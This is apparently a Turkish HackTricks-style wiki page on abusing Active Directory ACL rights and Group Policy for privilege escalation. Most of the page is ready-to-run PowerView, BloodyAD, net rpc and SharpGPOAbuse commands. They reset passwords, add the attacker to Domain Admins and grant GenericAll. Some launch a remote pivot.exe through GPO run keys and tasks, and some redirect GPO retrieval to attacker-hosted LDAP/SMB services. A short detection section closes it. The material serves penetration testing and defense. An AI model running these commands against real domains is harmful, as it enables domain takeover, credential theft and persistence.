# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Active Directory ACL/ACE’lerini kötüye kullanma

{{#include ../../../banners/hacktricks-training.md}}

**Bu sayfa çoğunlukla şu kaynaklardaki tekniklerin bir özetidir:** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **ve** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Daha fazla ayrıntı için orijinal makalelere bakın.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Silinmiş nesne ACL’lerinin kötüye kullanımı ve hesapları yeniden etkinleştirme hakkında bilgi için [AD Geri Dönüşüm Kutusu’ndan geri yükleme](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls) sayfasına bakın.

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Kullanıcı üzerinde GenericAll hakları**

Bu ayrıcalık, saldırgana hedef kullanıcı hesabı üzerinde tam denetim sağlar. `GenericAll` hakları `Get-ObjectAcl` komutuyla doğrulandıktan sonra saldırgan şunları yapabilir:

- **Hedefin parolasını değiştirme**: `net user <username> <password> /domain` kullanarak saldırgan kullanıcının parolasını sıfırlayabilir.
- Linux’ta Samba `net rpc` kullanarak SAMR üzerinden de aynı işlemi yapabilirsiniz:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Hesap devre dışıysa UAC işaretini temizleme**: `GenericAll`, `userAccountControl` özniteliğinin düzenlenmesine izin verir. Linux’ta BloodyAD, `ACCOUNTDISABLE` işaretini kaldırabilir:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Hedefli Kerberoasting**: Kullanıcının hesabına bir SPN atayarak hesabı Kerberoasting’e açık hâle getirin; ardından bilet verme bileti (TGT) özetlerini çıkarmak ve kırmayı denemek için Rubeus ile targetedKerberoast.py kullanın.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **Hedefli ASREPRoasting**: Kullanıcının ön kimlik doğrulamasını devre dışı bırakarak hesabını ASREPRoasting’e açık hâle getirin.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Gölge kimlik bilgileri / Anahtar Kimlik Bilgisi Bağlantısı**: Bir kullanıcı üzerinde `GenericAll` haklarıyla sertifika tabanlı bir kimlik bilgisi ekleyebilir ve parolasını değiştirmeden o kullanıcı olarak kimlik doğrulayabilirsiniz. Bkz.:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Grup üzerinde GenericAll hakları**

Saldırganın `Domain Admins` gibi bir grup üzerinde `GenericAll` hakları varsa bu ayrıcalık grup üyeliklerini değiştirmesine olanak tanır. Grubun ayırt edici adı `Get-NetGroup` ile belirlendikten sonra saldırgan şunları yapabilir:

- **Kendini Domain Admins grubuna ekleme**: Bu işlem doğrudan komutlarla veya Active Directory ya da PowerSploit gibi modüller kullanılarak yapılabilir.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Linux’ta, bir grup üzerinde GenericAll/üyelik yazma hakkınız varsa kendinizi istediğiniz gruplara eklemek için BloodyAD’den de yararlanabilirsiniz. Hedef grup “Remote Management Users” grubunun iç içe üyesiyse, bu gruba yetki veren ana makinelerde hemen WinRM erişimi kazanırsınız:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**Bilgisayar/kullanıcı üzerinde GenericAll / GenericWrite / Write**

Bir bilgisayar nesnesi veya kullanıcı hesabı üzerinde bu ayrıcalıklara sahip olmak şunları sağlar:

- **Kerberos kaynak tabanlı kısıtlanmış yetkilendirme**: Bir bilgisayar nesnesinin ele geçirilmesini sağlar.
- **Gölge kimlik bilgileri**: Gölge kimlik bilgileri oluşturma ayrıcalıklarından yararlanarak bir bilgisayar veya kullanıcı hesabını taklit etmek için bu tekniği kullanın.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Nesneyi devralınan OU izinlerinin kapsamına taşıma

Bir saldırı yolu, **hesabı taşıma haklarını** **hedef OU’dan devralınan yazma haklarıyla** birleştirebilir; bu durumda başlangıçta hiçbir sorumlu hesabın hassas özniteliklerini değiştiremiyor olsa bile bu mümkün olur. Kaynak nesnenin taşıma izinlerini ve hedefteki `CreateChild` iznini doğrulayın, nesneyi taşıyın ve ardından etkin DACL'yi yeniden denetleyin. Örneğin, powerview.py'nin `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` aracı kullanıcıyı taşır; bu OU'da devralınmış `GenericWrite` iznine sahip denetimli bir grup daha sonra bir [gölge kimlik bilgisi](shadow-credentials.md) ekleyebilir. Taşıma işlemi, devralınan izni tek başına oluşturmaz.<sup>[[18]](#references)</sup>

Bir OU üzerinde `GenericAll` izniniz varsa ancak uygun bir devralınmış ACE yoksa, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` alt öğeleri için bir ACE ekleyebilir. Hedef hesabı ayrıca sınayın: **AdminSDHolder tarafından korunan hesaplarda devralma devre dışıdır**; bu nedenle bir OU ACE'si sıradan kullanıcıları etkilerken korunan bir kullanıcıda etkili olmayabilir. Bkz. [AdminSDHolder ve SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Ayrı bir kötüye kullanım yolu, ayrıcalıklı bir zamanlanmış temizleme betiğinin saldırganın etkileyebildiği ACE'lere göre OU'ları seçip alt öğelerine `Set-ADObject -Clear adminCount` **ve** `$acl.SetAccessRuleProtection($False, $False)` komutlarını çalıştırmasıyla ortaya çıkar. OU DACL'sini değiştirebiliyorsanız, betiğin denetlediği gruba gerekli `ExtendedRight` veya `GenericAll` ACE'sini verin; görevi çağırma izniniz olduğunu da ayrıca doğrulayın. Böylece ayrıcalıklı görev, önceden korunan bir hesapta devralmayı yeniden etkinleştirerek OU ACE'sinin uygulanmasını sağlayabilir. Betik, tetikleme izni ve ortaya çıkan DACL'nin tam olarak ne olduğunu doğrulayın; yalnızca `adminCount` değerini temizlemek devralmayı yeniden etkinleştirmez ve SDProp, korunan gruplarda kalmaya devam eden hesapları yeniden koruyabilir.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**Grup üzerinde WriteProperty**

Bir kullanıcının belirli bir gruptaki (ör. `Domain Admins`) tüm nesneler üzerinde `WriteProperty` hakları varsa, şunları yapabilir:

- **Kendini Domain Admins grubuna ekleme**: `net user` ve `Add-NetGroupUser` komutlarının birlikte kullanılmasıyla gerçekleştirilebilen bu yöntem, etki alanı içinde ayrıcalık yükseltmeye olanak tanır.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Grup üzerinde Self (kendi üyeliği)**

Bu ayrıcalık, saldırganların grup üyeliğini doğrudan değiştiren komutlarla kendilerini `Domain Admins` gibi belirli gruplara eklemelerini sağlar. Aşağıdaki komut dizisi kullanılarak kişi kendini gruba ekleyebilir:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (kendi üyeliği)**

Benzer bir ayrıcalık olan bu izin, saldırganların ilgili gruplar üzerinde `WriteProperty` hakkına sahip olmaları durumunda grup özelliklerini değiştirerek kendilerini doğrudan gruplara eklemelerine olanak tanır. Bu ayrıcalığın doğrulanması ve kullanılması şu komutlarla gerçekleştirilir:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Bir kullanıcı üzerinde `User-Force-Change-Password` için `ExtendedRight` iznine sahip olmak, mevcut parolayı bilmeden parola sıfırlamaya olanak tanır. Bu hakkın doğrulanması ve kötüye kullanılması PowerShell veya alternatif komut satırı araçlarıyla gerçekleştirilebilir. Kullanıcının parolasını sıfırlamak için etkileşimli oturumlar ve etkileşimsiz ortamlara yönelik tek satırlık komutlar da dahil olmak üzere çeşitli yöntemler sunulur. Komutlar, basit PowerShell çağrılarından Linux'ta `rpcclient` kullanımına kadar uzanarak saldırı vektörlerinin çok yönlülüğünü gösterir.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**Grup üzerinde WriteOwner**

Bir saldırgan, bir grup üzerinde `WriteOwner` haklarına sahip olduğunu fark ederse grubun sahipliğini kendisine devredebilir. Söz konusu grup `Domain Admins` olduğunda bu özellikle ciddi sonuçlar doğurur; çünkü sahipliği değiştirmek grup öznitelikleri ve üyeliği üzerinde daha geniş bir denetim sağlar. İşlem, `Get-ObjectAcl` aracılığıyla doğru nesneyi belirlemeyi ve ardından sahibi SID veya ad üzerinden değiştirmek için `Set-DomainObjectOwner` kullanmayı içerir.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**Kullanıcı üzerinde GenericWrite**

Bu izin, saldırganın kullanıcı özelliklerini değiştirmesine olanak tanır. Özellikle, `GenericWrite` erişimiyle saldırgan, kullanıcının oturum açması sırasında kötü amaçlı bir betiğin çalıştırılması için kullanıcının oturum açma betiği yolunu değiştirebilir. Bunu yapmak için `Set-ADObject` komutu kullanılarak hedef kullanıcının `scriptpath` özelliği saldırganın betiğine işaret edecek şekilde güncellenir.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Kullanıcının [`scriptPath` özniteliği](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e) kapsamına alınmış daha dar bir `WriteProperty` ACE yeterli olabilir; `GenericWrite` gerekmez. Bu öznitelik iznini, etki alanının `SYSVOL\<domain>\scripts` veya `NETLOGON` ağacı altında yazılabilir bir betikle eşleştirin; ardından hedef kullanıcının oturum açıp betiğe erişme olasılığını değerlendirin. Betik, oturum açıldığında o kullanıcının bağlamında çalışır. Etkin AD ve dosya/paylaşım ACL'lerini ayrı ayrı inceleyin; eşleşen bir Allow ACE veya yazılabilir bir dizin tek başına yolun tamamını doğrulamaz.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**Grup üzerinde GenericWrite**

Bu ayrıcalıkla saldırganlar, kendilerini veya başka kullanıcıları belirli gruplara eklemek gibi işlemlerle grup üyeliğini değiştirebilir. Bu işlem bir kimlik bilgisi nesnesi oluşturmayı, bunu kullanarak kullanıcıları gruba ekleyip çıkarmayı ve PowerShell komutlarıyla üyelik değişikliklerini doğrulamayı içerir.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Linux'tan, grupta `GenericWrite` izniniz varsa Samba `net` üyeleri ekleyip çıkarabilir (PowerShell/RSAT kullanılamadığında yararlıdır):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## <span class="translation-source-anchor" id="writedacl--writeowner"></span>**DACL Yazma + Sahip Yazma**

Bir AD nesnesinin sahibi olmak ve üzerinde `WriteDACL` ayrıcalıklarına sahip olmak, saldırganın nesne üzerinde kendisine `GenericAll` ayrıcalıkları vermesine olanak tanır. Bu, ADSI manipülasyonu yoluyla gerçekleştirilir ve nesne üzerinde tam denetim ile grup üyeliklerini değiştirme olanağı sağlar. Buna rağmen, Active Directory modülünün `Set-Acl` / `Get-Acl` cmdlet'lerini kullanarak bu ayrıcalıklardan yararlanmaya çalışırken sınırlamalar vardır.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>WriteDACL/WriteOwner ile hızlı ele geçirme (PowerView)

Bir kullanıcı veya hizmet hesabı üzerinde `WriteOwner` ve `WriteDacl` izinlerine sahipseniz, eski parolayı bilmeden PowerView kullanarak hesabın tam denetimini ele geçirip parolasını sıfırlayabilirsiniz:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Yalnızca `WriteOwner` izniniz varsa, önce sahibi kendiniz olarak değiştirmeniz gerekebilir:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Parola sıfırlamasından sonra herhangi bir protokolle (SMB/LDAP/RDP/WinRM) erişimi doğrulayın.

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Etki Alanında Çoğaltma (DCSync)**

DCSync saldırısı, Etki Alanı Denetleyicisini taklit etmek ve kullanıcı kimlik bilgileri de dahil olmak üzere verileri eşitlemek için etki alanındaki belirli çoğaltma izinlerinden yararlanır. Bu güçlü teknik, `DS-Replication-Get-Changes` gibi izinler gerektirir; bu izinler, saldırganların Etki Alanı Denetleyicisine doğrudan erişmeden AD ortamındaki hassas bilgileri çıkarmasına olanak tanır.<sup>[[5]](#references)</sup> [**DCSync saldırısı hakkında daha fazla bilgi edinin.**](../dcsync.md)

## GPO Yetkilendirmesi <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>GPO yetkilendirmesi

Grup İlkesi Nesnelerini (GPO'ları) yönetmek için devredilen erişim, önemli güvenlik riskleri oluşturabilir. Örneğin, `offense\spotless` gibi bir kullanıcıya GPO yönetim hakları devredilirse, bu kullanıcı **WriteProperty**, **WriteDacl** ve **WriteOwner** gibi ayrıcalıklara sahip olabilir. PowerView kullanılarak tespit edildiği üzere bu izinler kötü amaçlarla istismar edilebilir: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>GPO İzinlerini Sayımlama

Hatalı yapılandırılmış GPO'ları belirlemek için PowerSploit cmdlet'leri zincirleme kullanılabilir. Böylece belirli bir kullanıcının yönetme iznine sahip olduğu GPO'lar keşfedilebilir: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Belirli Bir İlkenin Uygulandığı Bilgisayarlar**: Belirli bir GPO'nun hangi bilgisayarlara uygulandığını belirlemek ve böylece olası etkinin kapsamını anlamak mümkündür. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Belirli Bir Bilgisayara Uygulanan İlkeler**: Belirli bir bilgisayara hangi ilkelerin uygulandığını görmek için `Get-DomainGPO` gibi komutlar kullanılabilir.

**Belirli Bir İlkenin Uygulandığı OU'lar**: Belirli bir ilkeden etkilenen kuruluş birimleri (OU'lar), `Get-DomainOU` kullanılarak belirlenebilir.

GPO'ları sayımlamak ve içlerindeki sorunları bulmak için [**GPOHound**](https://github.com/cogiceo/GPOHound) aracını da kullanabilirsiniz.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>GPO'yu İstismar Etme - New-GPOImmediateTask

Hatalı yapılandırılmış GPO'lar, örneğin hemen çalıştırılacak zamanlanmış bir görev oluşturularak kod yürütmek için istismar edilebilir. Bu yöntemle etkilenen makinelerde bir kullanıcı yerel yöneticiler grubuna eklenebilir ve ayrıcalıkları önemli ölçüde yükseltilebilir:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>GroupPolicy modülü - GPO'yu İstismar Etme

GroupPolicy modülü yüklüyse, yeni GPO'lar oluşturup bunları bağlamaya ve etkilenen bilgisayarlarda arka kapıları çalıştırmak için kayıt defteri değerleri gibi tercihleri ayarlamaya olanak tanır. Bu yöntemde GPO'nun güncellenmesi ve komutun çalıştırılması için kullanıcının bilgisayarda oturum açması gerekir:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - GPO'yu İstismar Etme

SharpGPOAbuse, yeni GPO'lar oluşturmak zorunda kalmadan görevler ekleyerek veya ayarları değiştirerek mevcut GPO'ları istismar etme yöntemi sunar. Bu araç, değişiklikleri uygulamadan önce mevcut GPO'ların değiştirilmesini veya yeni GPO'lar oluşturmak için RSAT araçlarının kullanılmasını gerektirir:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>İlke Güncellemesini Zorla

GPO güncellemeleri genellikle yaklaşık 90 dakikada bir gerçekleşir. Bu süreci, özellikle bir değişiklik yaptıktan sonra hızlandırmak için hedef bilgisayarda `gpupdate /force` komutu kullanılarak ilke güncellemesi hemen zorlanabilir. Bu komut, GPO'larda yapılan değişikliklerin bir sonraki otomatik güncelleme döngüsü beklenmeden uygulanmasını sağlar.

### <span class="translation-source-anchor" id="under-the-hood"></span>Kaputun Altında

`Misconfigured Policy` gibi belirli bir GPO'nun Zamanlanmış Görevleri incelendiğinde, `evilTask` gibi görevlerin eklendiği doğrulanabilir. Bu görevler, sistem davranışını değiştirmeyi veya ayrıcalıkları yükseltmeyi amaçlayan betikler ya da komut satırı araçlarıyla oluşturulur.

`New-GPOImmediateTask` tarafından oluşturulan XML yapılandırma dosyasında gösterildiği gibi, görevin yapısı; yürütülecek komut ve tetikleyicileri de dahil olmak üzere zamanlanmış görevin ayrıntılarını belirtir. Bu dosya, zamanlanmış görevlerin GPO'lar içinde nasıl tanımlanıp yönetildiğini gösterir ve ilke uygulamasının bir parçası olarak rastgele komutlar veya betikler yürütme yöntemi sunar.

### <span class="translation-source-anchor" id="users-and-groups"></span>Kullanıcılar ve Gruplar

GPO'lar, hedef sistemlerdeki kullanıcı ve grup üyeliklerinin değiştirilmesine de olanak tanır. Saldırganlar, Users and Groups ilke dosyalarını doğrudan düzenleyerek kullanıcıları yerel `administrators` grubu gibi ayrıcalıklı gruplara ekleyebilir. Bu, GPO yönetimi izinlerinin devredilmesiyle mümkündür; bu izinler, yeni kullanıcılar eklemek veya grup üyeliklerini değiştirmek için ilke dosyalarının değiştirilmesine olanak tanır.

Users and Groups XML yapılandırma dosyası, bu değişikliklerin nasıl uygulandığını belirtir. Bu dosyaya girdiler eklenerek belirli kullanıcılara etkilenen sistemlerde yükseltilmiş ayrıcalıklar verilebilir. Bu yöntem, GPO'ları değiştirerek ayrıcalık yükseltmek için doğrudan bir yol sunar.

Yerel grup üyeliği ve kullanıcı hakları gibi güvenlik ayarları için, uygulanan GPO şablonunu `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` konumunda ve `SecEdit` dizininin ACL'sinde de inceleyin. Yazılabilir bir dizin veya dosya, inceleme için bir ipucudur: değişikliğin etkili olabilmesi için SYSVOL paylaşımına etkin erişim, engelleme ve devralınan ACL'ler, Grup İlkesi kapsayıcısının izinleri, ilkenin kapsamı ve istemci yenilemesi de belirleyicidir. Yalnızca “GPO Managers” adlı bir gruba üye olmak, düzenleme hakkını kanıtlamaz. [Microsoft, bu şablon yolunu ve Grup İlkesi kapsayıcısı/şablonu ayrımını belgeliyor.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Ayrıca, oturum açma/kapatma betiklerinden yararlanma, otomatik çalıştırma için kayıt defteri anahtarlarını değiştirme, .msi dosyaları aracılığıyla yazılım yükleme veya hizmet yapılandırmalarını düzenleme gibi kod yürütme ya da kalıcılığı sürdürme yöntemleri de değerlendirilebilir. Bu teknikler, GPO'ları kötüye kullanarak erişimi sürdürmek ve hedef sistemleri denetlemek için çeşitli yollar sunar.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>GPC/GPT alımını kimliği doğrulanmış sahte hizmetlere yönlendirme

Bir GPO, üst verileri içeren bir LDAP **Grup İlkesi Kapsayıcısı (GPC)** ve ilke dosyalarını içeren, SMB üzerinde barındırılan bir **Grup İlkesi Şablonundan (GPT)** oluşur. Yenileme sırasında istemci, kapsayıcının `gPLink` değerini izler, başvurulan GPC'yi ve `gPCFileSysPath` değerini okur, ardından GPT'yi bu UNC yolundan indirir. Dolayısıyla, GPC'nin kendisine veya bir OU, Site ya da Domain'in `gPLink` değerine yazma erişimi, ayrıcalıklı ilke işleme yetkisine dönüştürülebilir.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>GPOddity ile `gPCFileSysPath` zehirleme

Denetlenen sorumlu, hedef GPC'ye doğrudan veya **LDAP'ye NTLM aktarımı** yoluyla yazabiliyorsa, `gPCFileSysPath` değerini saldırganın barındırdığı bir UNC yolu ile değiştirin. [GPOddity](https://github.com/synacktiv/GPOddity), LDAP değişikliğini otomatikleştirir ve Grup İlkesi istemcisinin şu kimlikle yürüttüğü, modül tabanlı ilke dosyaları veya bir Immediate Task içeren kötü amaçlı bir GPT sunar: `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Anonim veya kimlik bilgilerini dikkate almayan bir SMB paylaşımı, güncel Windows istemcilerinde yeterli değildir: SMB Secure Negotiate, kimlik doğrulamanın başarılı olduğunun kanıtlanmasını gerektirir; bu nedenle sahte hizmetin etki alanı kimliğini doğrulaması, SMB oturum anahtarını türetmesi ve yanıtlarını doğru şekilde imzalaması gerekir. Gömülü modda GPOddity'yi denetlenen bir makine hesabı ve bu hesabın hizmet anahtarıyla yapılandırın; ardından `[COMMANDS]` bölümünde bilgisayar veya kullanıcı tarafı yükünü seçin.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Kullanıcı GPO'suna ilişkin uç durum:** MS16-072'den sonra Windows, **aynı TCP bağlantısında** yine de iki SMB2 oturumu oluşturur: kullanıcı oturumu `GPT.INI` dosyasını, ardından bilgisayar hesabı oturumu `ScheduledTasks.xml` gibi etkin yapılandırma bilgilerini okur. Bu nedenle sahte bir sunucu, kimlik doğrulama durumunu, oturum anahtarlarını ve imzalama anahtarlarını yalnızca sokete göre değil, SMB2 `SessionId` değerine göre dizinlemelidir. GPOddity/OUned içine gömülü Scapy çatalı, bunu `SMBStreamSocketMultiplexing` ve çoklamayı destekleyen bir `SMBServer` aracılığıyla uygular; tek oturumlu Impacket/Scapy sunucuları aksi halde yanlış imzalama durumunu yeniden kullanır ve kullanıcı ilkelerinde başarısız olur.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>OUned ile `gPLink` zehirleme

Bir OU, Site veya Domain üzerinde `WriteGPLink`, `GenericWrite` ya da eşdeğer denetime sahip bir saldırgan, GPC DN'si saldırganın denetimindeki bir LDAP ana bilgisayarı tarafından sunulan bir bağlantı ekleyebilir. Bu yöntem ilk olarak Petros Koutroumpis tarafından tanıtılmıştır; [OUned](https://github.com/synacktiv/OUned), LDAP yazma işlemini ve kötü amaçlı GPC/GPT zincirini otomatikleştirir.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Kurban önce sahte LDAP hizmetinde kimlik doğrulaması yapar ve `gPCFileSysPath` değeri sahte SMB hizmetini gösteren bir GPC alır; ardından SMB'de kimlik doğrulaması yapar ve sağlanan GPT'yi uygular. Bu nedenle OUned için LDAP SPN'sine sahip bir hesap, SMB için HOST SPN'sine sahip bir makine hesabı (aynı makine hesabı her ikisini de karşılayabilir) ve 389 ile 445 numaralı bağlantı noktalarını operatörün ana bilgisayarına yönlendiren DNS çözümlemesi veya ters yönlendirme gerekir.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

OUned'in Scapy ile gömülü LDAP sunucusu Kerberos/SPNEGO'yu gerçek denetimli hizmet anahtarıyla doğrular ve JSON'dan rastgele GPC verileri sunar. Boş JSON anahtarı rootDSE'yi modeller, `base64:` önekleri ikili değerleri belirtir ve sunucu ekleme/silme/değiştirme/arama işlemlerini ve `BASE`, `LEVEL` ile `SUBTREE` aramalarını destekler; korumasız, bütünlük korumalı veya gizlilik korumalı bağlantı kurabilir. Bu özellik, başka bir Windows bileşeni saldırganın denetimindeki bir LDAP başvurusunu izlerken kimliği doğrulanmış LDAP kullanmakta ısrar ettiğinde hizmetin yeniden kullanılmasını sağlar.<sup>[[15]](#references)</sup>

Bir hesap parolasını sahte bir etki alanına eşitlemenin tüm Kerberos anahtarlarını yeniden oluşturduğunu varsaymayın: RC4 paroladan türetilirken AES string-to-key, asıl hesabın ana bilgisayar/etki alanı bilgilerinden türetilen bir salt da kullanır. Gerçek hesap AES anahtarını `KerberosSSP`'ye sağlamak, makine hesabının kendi kendine yazılabilir `msDS-SupportedEncryptionTypes` değerinde tespit edilebilir bir değişiklik yaparak RC4'ü zorlamayı önler.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Tespit için korelasyonlar

`gPCFileSysPath` veya `gPLink` değişikliklerini GPO sürüm değişiklikleri ve yeni Immediate/Scheduled Task XML dosyalarıyla ilişkilendirin. Beklenmeyen adlandırma bağlamlarına yönelik bağlantıları, onaylı DC/SYSVOL kümesinin dışındaki UNC ana bilgisayarlarını, makine hesabı adlarını başka yerlere yönlendiren DNS kayıtlarını, alışılmadık makine hesaplarına ait LDAP/CIFS hizmet biletlerini ve RC4'ü etkinleştiren `msDS-SupportedEncryptionTypes` değişikliklerini araştırın.<sup>[[15]](#references)</sup>

